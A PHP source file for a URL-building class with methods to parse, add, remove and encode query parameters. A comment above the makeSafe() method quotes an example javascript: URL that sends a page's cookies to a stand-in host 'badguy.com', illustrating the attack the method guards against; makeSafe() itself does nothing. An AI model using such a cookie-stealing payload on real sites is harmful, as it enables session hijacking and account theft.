<?php
// File Url.php - Class for building and manipulating URLs
//
// Copyright (c) 2012 Andrew Fisher, WeybridgePC
// Contact the author and copyright holder at http://www.atf.me.uk/
namespace atf\core;

class Url extends AnObject
{ private $queryString = array();
  private $baseUrl = '';

  public function __construct( $url = '' )
  { $components = parse_url( $url );
    if (isset($components['path'])) $this->baseUrl = $components['path'];
    if (isset($components['query']))
    { foreach (explode( '&', $components['query']) as $keyValuePair)
      { if (strpos( $keyValuePair, '=' ) !== false)
        { list($key,$value) = explode( '=', $keyValuePair );
          $this->queryString[urldecode($key)] = urldecode( $value );
        }
        else $this->queryString[urldecode($keyValuePair)] = '';
    } }
    for ($i = 1; $i < func_num_args(); $i += 2)
      $this->queryString[ func_get_arg( $i ) ] = (string) func_get_arg( $i + 1 );
  }

  static public function newAbs( $url = '' )
  { $url = new Url( $url );
    for ($i = 1; $i < func_num_args(); $i += 2)
      $url->queryString[ func_get_arg( $i ) ] = (string) func_get_arg( $i + 1 );
    if (!$url->baseUrl) $url->baseUrl = $_SERVER['SCRIPT_NAME'];
    return $url;
  }    

    public function add( $arg, $value = null )
    {
        if (func_num_args() == 1) {
            // A single argument should be a querystring containing zero or more
            // arg=val pairs seperated by commas.
            parse_str( $arg, $args );
            $this->queryString = array_merge($this->queryString, $args);
            return $this;
        }
        assert( (func_num_args() % 2) == 0 );
        for ($i = 0; $i < func_num_args(); $i += 2) {
            $this->queryString[func_get_arg($i)] = (string) func_get_arg($i+1);
        }
        return $this;
    }

  public function __toString()
  { $url = $this->baseUrl;
    if (empty($this->queryString))
      // Note we avoid returning a completely empty string.
      return $url ? $url : $_SERVER['SCRIPT_NAME'];
    return $url . '?' . http_build_query( $this->queryString );
  }

  public function asAttribute()
  { return '"' . htmlspecialchars( (string) $this ) . '"';
  }

  /** remove a querystring argument from the url
   *
   * @param string $arg  the name of the parameter to be removed.
   */
  public function remove( string $arg )
  {
      if (array_key_exists( $arg, $this->queryString )) {
          unset( $this->queryString[$arg] );
      }
  }
  
  // =====================================================================================
  // U r l -> M a k e S a f e
  // ========================
  // Forces the URL to a form safe for use in an HREF or SRC attribute.
  // This is for use in cases where the URL is derived from user input and we need to
  // protect ourselves from cases such as user input resulting in a URL like
  //      javascript:var x=new XMLHttpRequest();x.open("GET","//badguy.com/?x="+
  //                                                       document.cookie,true);x.send();
  public function makeSafe()
  { // At the time of writing, class Url doesn't allow a change of protocol, so no
    // precautions need be taken.
    return $this;
  }

  public function urlEncoded()
  { return urlencode( (string) $this );
  }
}
?>
